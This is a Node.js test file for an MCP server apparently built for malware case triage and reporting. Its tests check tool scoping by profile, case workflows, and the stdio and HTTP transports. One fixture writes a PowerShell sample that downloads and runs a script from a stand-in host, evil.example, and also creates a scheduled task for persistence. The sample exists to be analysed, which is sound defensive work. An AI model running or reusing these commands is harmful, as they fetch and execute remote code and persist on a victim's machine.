// tests/re_mcp_server.test.js
// Wave 4.6: local quarscope-re-mcp server (stdio + loopback HTTP), scoped
// profiles, case/evidence resources, playbook prompts, golden mcp_inspect tests.
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { PassThrough } = require('stream');
const { spawnSync } = require('child_process');

const ROOT = path.join(__dirname, '..');
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'quarscope-re-mcp-test-'));
process.env.QUARSCOPE_DATA_DIR = tmp;
process.env.QUARSCOPE_RE_MCP_QUIET = '1';
const reMcp = require('../src/re_mcp_server');
const insp = require('../src/mcp_inspect');
const reProduct = require('../src/re_product');

test('4.6: quarscope-re-mcp passes mcp_inspect golden checks and profile scoping', async () => {
  const admin = reMcp.createReMcpServer({ profile: 'case-admin', allowedRoots: [tmp] });
  const report = await insp.inspect(admin);
  assert.equal(report.summary.verdict, 'pass', JSON.stringify(report.summary.failures));
  assert.ok(report.checks.length >= 8);
  assert.equal(report.checks.every((c) => c.ok), true, JSON.stringify(report.checks.filter((c) => !c.ok)));
  const adminTools = admin.toolsList().map((t) => t.name);
  for (const n of ['re_case_list', 're_case_report', 're_case_board', 're_case_playbook', 're_case_verify', 're_case_create', 're_case_add', 're_case_triage', 're_case_build_report', 're_case_export', 're_case_analyze']) assert.ok(adminTools.includes(n), 'missing admin tool ' + n);
  for (const t of admin.toolsList()) {
    assert.equal(typeof t.description, 'string');
    assert.equal(t.inputSchema.type, 'object');
    assert.ok(t.annotations && typeof t.annotations.readOnlyHint === 'boolean');
  }
  const analyst = reMcp.createReMcpServer({ profile: 'analyst', allowedRoots: [tmp] });
  const analystTools = analyst.toolsList().map((t) => t.name);
  assert.ok(analystTools.includes('re_case_list') && analystTools.includes('re_case_report'));
  for (const n of ['re_case_create', 're_case_add', 're_case_triage', 're_case_build_report', 're_case_export', 're_case_analyze']) assert.equal(analystTools.includes(n), false, 'analyst profile must not list ' + n);
  const denied = await analyst.callTool('re_case_create', { name: 'nope' });
  assert.equal(denied.ok, false);
  assert.equal(denied.code, 'PROFILE_FORBIDDEN');
  const deniedRpc = await analyst.dispatch({ jsonrpc: '2.0', id: 9, method: 'tools/call', params: { name: 're_case_create', arguments: { name: 'nope' } } });
  assert.equal(deniedRpc.result.isError, true);
  assert.equal(JSON.parse(deniedRpc.result.content[0].text).code, 'PROFILE_FORBIDDEN');
  // Tool results are profile-scoped even if someone bypasses tools/list.
  const analystInspect = await insp.inspect(analyst);
  assert.equal(analystInspect.summary.verdict, 'pass', JSON.stringify(analystInspect.summary.failures));
  assert.throws(() => reMcp.createReMcpServer({ profile: 'superadmin' }), /unknown profile/);
});

test('4.6: case-admin -> analyst workflow, resources, prompts and allowed-root enforcement', async () => {
  const projectRoot = path.join(tmp, 'root');
  fs.mkdirSync(projectRoot, { recursive: true });
  const fixture = path.join(projectRoot, 'lure.ps1');
  fs.writeFileSync(fixture, 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")\nschtasks /create /tn Updater /tr a.ps1\n');
  const outside = path.join(tmp, 'outside.ps1');
  fs.writeFileSync(outside, 'Write-Output "outside"\n');
  const admin = reMcp.createReMcpServer({ profile: 'case-admin', allowedRoots: [projectRoot] });
  const created = await admin.callTool('re_case_create', { name: 'MCP case' });
  assert.equal(created.ok, true, JSON.stringify(created));
  const id = created.case.id;
  const outsideRes = await admin.callTool('re_case_add', { caseId: id, path: outside });
  assert.equal(outsideRes.ok, false);
  assert.match(String(outsideRes.error), /outside|allowed root/i);
  const added = await admin.callTool('re_case_add', { caseId: id, path: fixture });
  assert.equal(added.ok, true, JSON.stringify(added));
  const triaged = await admin.callTool('re_case_triage', { caseId: id });
  assert.equal(triaged.ok, true, JSON.stringify(triaged));
  const built = await admin.callTool('re_case_build_report', { caseId: id });
  assert.equal(built.ok, true, JSON.stringify(built));
  assert.ok(built.report && built.report.ledger.length >= 1 && built.markdown.includes('Evidence ledger'));
  const exported = await admin.callTool('re_case_export', { caseId: id, format: 'yara' });
  assert.equal(exported.ok, true, JSON.stringify(exported));
  assert.match(exported.content, /DRAFT/);

  const analyst = reMcp.createReMcpServer({ profile: 'analyst', allowedRoots: [projectRoot] });
  const list = await analyst.callTool('re_case_list', {});
  assert.ok(list.cases.some((c) => c.id === id));
  const got = await analyst.callTool('re_case_get', { caseId: id });
  assert.equal(got.ok, true);
  assert.equal(got.case.artifacts.length, 1);
  const art = await analyst.callTool('re_case_artifact', { caseId: id, artifactId: 'A1' });
  assert.equal(art.ok, true);
  assert.ok(art.evidence && art.markdown.includes('Static triage'));
  const report = await analyst.callTool('re_case_report', { caseId: id });
  assert.equal(report.ok, true);
  assert.ok(report.markdown.includes('ATT&CK mapping'));
  const board = await analyst.callTool('re_case_board', { caseId: id });
  assert.equal(board.ok, true);
  assert.equal(board.artifacts.length, 1);
  assert.ok(Array.isArray(board.relations));
  const playbook = await analyst.callTool('re_case_playbook', { caseId: id, playbook: 'script' });
  assert.equal(playbook.ok, true);
  assert.equal(playbook.playbook, 'script');
  assert.ok(playbook.prompt.includes('Playbook: Script analysis'));
  const verified = await analyst.callTool('re_case_verify', { caseId: id });
  assert.equal(verified.ok, true);
  const timeline = await analyst.callTool('re_case_timeline', { caseId: id });
  assert.equal(timeline.ok, true);
  assert.ok(timeline.events.length >= 3);

  // Resources and prompts.
  const resList = analyst.resourcesList();
  assert.ok(resList.some((r) => r.uri === 'quarscope-re://version'));
  assert.ok(resList.some((r) => r.uri === 'quarscope-re://cases'));
  assert.ok(resList.some((r) => r.uri === 'quarscope-re://case/' + id + '/report'));
  const versionRes = await analyst.dispatch({ jsonrpc: '2.0', id: 1, method: 'resources/read', params: { uri: 'quarscope-re://version' } });
  assert.equal(JSON.parse(versionRes.result.contents[0].text).name, 'QuarScope RE');
  const reportRes = await analyst.dispatch({ jsonrpc: '2.0', id: 2, method: 'resources/read', params: { uri: 'quarscope-re://case/' + id + '/report' } });
  assert.ok(reportRes.result.contents[0].text.includes('MCP case'));
  const boardRes = await analyst.dispatch({ jsonrpc: '2.0', id: 3, method: 'resources/read', params: { uri: 'quarscope-re://case/' + id + '/board' } });
  assert.equal(JSON.parse(boardRes.result.contents[0].text).caseId, id);
  const missingRes = await analyst.dispatch({ jsonrpc: '2.0', id: 4, method: 'resources/read', params: { uri: 'quarscope-re://nope' } });
  assert.equal(missingRes.result.isError, true);
  assert.ok(analyst.promptsList().some((p) => p.name === 'case_playbook'));
  const promptRes = await analyst.dispatch({ jsonrpc: '2.0', id: 5, method: 'prompts/get', params: { name: 'case_playbook', arguments: { caseId: id, playbook: 'script' } } });
  assert.ok(promptRes.result.messages[0].content.text.includes('ev_'));
  const briefRes = await analyst.dispatch({ jsonrpc: '2.0', id: 6, method: 'prompts/get', params: { name: 'case_triage_brief', arguments: { caseId: id } } });
  assert.ok(briefRes.result.messages[0].content.text.includes('[A1]'));
  const badPrompt = await analyst.dispatch({ jsonrpc: '2.0', id: 7, method: 'prompts/get', params: { name: 'missing', arguments: {} } });
  assert.ok(badPrompt.error && badPrompt.error.code === -32602);
});

test('4.6: stdio line transport and loopback HTTP transport respond to MCP requests', async () => {
  const input = new PassThrough();
  const output = new PassThrough();
  const srv = reMcp.startStdio({ input, output, profile: 'analyst', allowedRoots: [tmp] });
  const received = [];
  let buf = '';
  output.setEncoding('utf8');
  const waitFor = (n) => new Promise((resolve, reject) => {
    const timer = setTimeout(() => reject(new Error('stdio timeout; got ' + received.length)), 3000);
    const onData = (d) => {
      buf += d;
      let idx;
      while ((idx = buf.indexOf('\n')) >= 0) {
        const line = buf.slice(0, idx); buf = buf.slice(idx + 1);
        if (line.trim()) received.push(JSON.parse(line));
      }
      if (received.length >= n) { clearTimeout(timer); output.off('data', onData); resolve(); }
    };
    output.on('data', onData);
  });
  const pending = waitFor(2);
  input.write(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: {} }) + '\n');
  input.write(JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list', params: {} }) + '\n');
  await pending;
  assert.equal(received.find((m) => m.id === 1).result.serverInfo.name, 'quarscope-re');
  assert.ok(received.find((m) => m.id === 2).result.tools.some((t) => t.name === 're_case_list'));
  srv.close(); input.end(); output.end();

  const http = reMcp.startHttp(0, '127.0.0.1', { profile: 'analyst', token: 'test-token' });
  await new Promise((resolve) => http.listening ? resolve() : http.once('listening', resolve));
  const port = http.address().port;
  try {
    const unauth = await fetch('http://127.0.0.1:' + port + '/mcp', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ping' }) });
    assert.equal(unauth.status, 401);
    const ok = await fetch('http://127.0.0.1:' + port + '/mcp', {
      method: 'POST', headers: { 'Content-Type': 'application/json', Authorization: 'Bearer test-token' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'initialize', params: {} }),
    });
    assert.equal(ok.status, 200);
    const data = await ok.json();
    assert.equal(data.result.serverInfo.name, 'quarscope-re');
    const notif = await fetch('http://127.0.0.1:' + port + '/mcp', {
      method: 'POST', headers: { 'Content-Type': 'application/json', Authorization: 'Bearer test-token' },
      body: JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized', params: {} }),
    });
    assert.equal(notif.status, 202);
  } finally {
    await new Promise((resolve) => http.close(resolve));
  }
});

test('4.6: bin/quarscope-re-mcp exposes --version and is registered in package bin', () => {
  const pkg = require('../package.json');
  assert.equal(pkg.bin['quarscope-re-mcp'], 'bin/quarscope-re-mcp.js');
  const r = spawnSync(process.execPath, [path.join(ROOT, 'bin', 'quarscope-re-mcp.js'), '--version'], { encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout.trim(), reProduct.VERSION);
});
